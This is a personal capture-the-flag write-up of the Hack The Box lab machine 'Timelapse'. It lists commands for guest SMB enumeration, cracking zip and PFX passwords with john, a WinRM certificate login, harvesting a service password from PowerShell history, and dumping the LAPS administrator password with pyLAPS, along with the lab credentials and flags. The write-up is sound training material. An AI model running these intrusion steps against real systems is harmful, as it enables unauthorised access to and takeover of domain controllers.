# Enumeration

| Property              | Value                                                     |
| --------------------- | --------------------------------------------------------- |
| IP                    | 10.10.11.152                                              |
| OS family             | Windows                                                   |
| Ports                 | 53,88,135,139,389,445,464,593,636,3268,3269,5986,9389,... |
| Domain                | timelapse.htb                                             |
| Hostname              |                                                           |
| Web server            |                                                           |
| Web server language   |                                                           |
| Web server frameworks |                                                           |

## Foothold
Initial enumeration
- Interesting ports: DNS, Kerberos, RPC, SMB, LDAP, maybe port 5986 since I don't know it

SMB
- Can access SMB shares as guest. There's an interesting share called "Shares".
	- Has some files for "LAPS" configuration, including an MSI install file
		- Microsoft LAPS is used to manage local administrator account passwords
	- Can use `john` to crack the password for the zip file, which is `supremelegacy`
	- Unzipping winrm_backup.zip gives us a PFX file, which contains a certificate
		- Try to view the cert with `openssl pkcs12 -in legacyy_dev_auth.pfx -info`
		- PFX is also password-protected, so we use `pfx2john` and try to crack it with  `john --format=pfx --wordlist=$ROCKYOU pfx_hash.txt`, getting us the password `thuglegacy` -> "Import password" = thuglegacy, "PEM passphrase" = supremelegacy
		- Can reuse `supremelegacy` as the PEM passphrase -> find `subject=CN=Legacyy`, so maybe `Legacyy` is a username
- Google "winrm pfx" to find we could use it for auth with `evil-winrm -i $ip -c pub.pem -k priv.pem -S -r timelapse.htb` -> need public and private key in PEM Format

Commands
```bash
smbclient -U 'guest%' -L $ip
smbclient -U 'guest%' //$ip/Shares  # recurse on; prompt off; mget *

# Messing with the files from the SMB share + some password cracking.
unzip winrm_backup.zip  # Password-protected
zip2john winrm_backup.zip > winrm_backupzip_z2j_hash.txt
john --format=PKZIP --wordlist=$ROCKYOU winrm_backupzip_z2j_hash.txt
pfx2john legacyy_dev_auth.pfx > pfx_hash.txt
john --format=pfx --wordlist=$ROCKYOU pfx_hash.txt
openssl pkcs12 -in legacyy_dev_auth.pfx -info

# Using PFX certificate for shell
openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -out privkey.pem
openssl pkcs12 -in legacyy_dev_auth.pfx -clcerts -nokeys -out pubkey.pem
evil-winrm -i $ip -c pubkey.pem -k privkey.pem -S -r timelapse.htb  # Shell!
```
## Privilege escalation
Logged in as timelapse\legacyy
- Tried to run reverse shell with `revy.exe`, but couldn't
	- x64 failed to run due to software differences -> kinda makes sense since there's a user named "legacy"
	- x86 failed due to malware protection
- `gci Env:` finds the architecture and OS: AMD64, Windows_NT
- `net group $group` finds interesting group memberships
	- Development: legacyy
	- Domain Admins: payl0ad, thecybergeek, TRX
	- HelpDesk: babywyrm, sinfulz
	- LAPS_Readers: svc_deploy

- Abusing LAPS to find or change the local admin password
	- Would have to compromise user `svc_deploy`
	- Want to check if user can indeed change/read admin password
	- Should eventually be able to get the password with `Get-AdmPwdPassword -ComputerName DC01`
	- Installing AdmPwd -> first try from official source

Automated enum
- Winpeas
	- finds bash.exe at `C:\Windows\WinSxS\amd64_microsoft-windows-lxss-bash_31bf3856ad364e35_10.0.17763.1_none_3061487514bb83f7\bash.exe`
	- finds a password in `C:\Users\legacyy\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt` -> password is `E3R$Q62^12p7PLlC%KWaxuaV` and seems to be for `svc_deploy` -> works as SMB creds, but can't be used for `evil-winrm`
		- Should check out that ConsoleHost_history.txt file -> can't reuse the line with `Invoke-Command` because the certificate on the computer is expired
		- Found LAPS DLL at `C:\Program Files\LAPS\CSE\`
	- Can apparently log in as svc_deploy using `evil-winrm -S`

LAPS exploitation
- Lots of Googling leads me to `pyLAPS` to abuse LAPS privileges -> run `python3 pyLAPS.py --action get -d $ip -u $user -p $pass` to extract passwords for computer DC01: `DC01$ : ..e/92Cj8W@([]7!m;$;jj.Q` -> so local admin password should be `..e/92Cj8W@([]7!m;$;jj.Q`

ConsoleHost_history.txt
```
whoami
ipconfig /all
netstat -ano |select-string LIST

$so = New-PSSessionOption -SkipCACheck -SkipCNCheck -SkipRevocationCheck
$p = ConvertTo-SecureString 'E3R$Q62^12p7PLlC%KWaxuaV' -AsPlainText -Force
$c = New-Object System.Management.Automation.PSCredential ('svc_deploy', $p)

invoke-command -computername localhost -credential $c -port 5986 -usessl -SessionOption $so -scriptblock {whoami}

get-aduser -filter * -properties *
exit

```

| Property       | Value            |
| -------------- | ---------------- |
| Internal ports | Same as external |
| Processes      |                  |
| Architecture   | AMD64            |
| Kernel version |                  |
| OS name        | Windows NT       |
| Mounts         |                  |
| Hostname       | DC01             |

Commands
```bash

```
```powershell
net user  # Found many users
gci Env:  # Finds architecture
net group LAPS_Readers  # Also for Development, HelpDesk, and Domain Admins

# Attempt BloodHound/SharpHound usage for extra info
. ./SharpHound.ps1
Invoke-BloodHound -CollectionMethods All -ZipFilename bro.zip -OutputDirectory C:\Users\legacyy\Documents
bloodhound-cli restart

# Automated enum
. ./winPEAS.ps1  # Finds svc_deploy:E3R$Q62^12p7PLlC%KWaxuaV
. ./PowerView.ps1
nxc smb $ip -u svc_deploy -p 'E3R$Q62^12p7PLlC%KWaxuaV'  # Works!

# Shell as svc_deploy
evil-winrm -i $ip -u svc_deploy -p 'E3R$Q62^12p7PLlC%KWaxuaV' -S
python3 pyLAPS.py --action get -d $ip -u $user -p $pass  # ..e/92Cj8W@([]7!m;$;jj.Q
evil-winrm -i $ip -u administrator -p '..e/92Cj8W@([]7!m;$;jj.Q' -S  # Works, but there's no root.txt!
cat C:\Users\TRX\Desktop\root.txt
```
# Data
Users

| Username      | Password                   | Hash | Email | Comments |
| ------------- | -------------------------- | ---- | ----- | -------- |
|               | supremelegacy              |      |       |          |
|               | thuglegacy                 |      |       |          |
| legacyy       |                            |      |       |          |
| Administrator | `..e/92Cj8W@([]7!m;$;jj.Q` |      |       |          |
| babywyrm      |                            |      |       |          |
| payl0ad       |                            |      |       |          |
| sinfulz       |                            |      |       |          |
| svc_deploy    | `E3R$Q62^12p7PLlC%KWaxuaV` |      |       |          |
| thecybergeek  |                            |      |       |          |
| TRX           |                            |      |       |          |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
```

# Flags

| user.txt | 827016bde30cf9902bdf8a83de0d941b |
| -------- | -------------------------------- |
| root.txt | c24350546fd154d7610575e3aa51b7a7 |
# Lessons learned
Misc
- WinPEAS "Checking Service Registry Permissions" is super slow, would prefer to skip
- PowerView.ps1 has useful AD enum commands
- Always use `evil-winrm -S` when using it over port 5986 (SSL enabled) instead of 5985
- Exploit LAPS with `pyLAPS` from `https://github.com/p0dalirius/pyLAPS`
- Check ConsoleHistory on Windows machines as an equivalent to bash_history: `C:\Users\"$env:username"\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt`
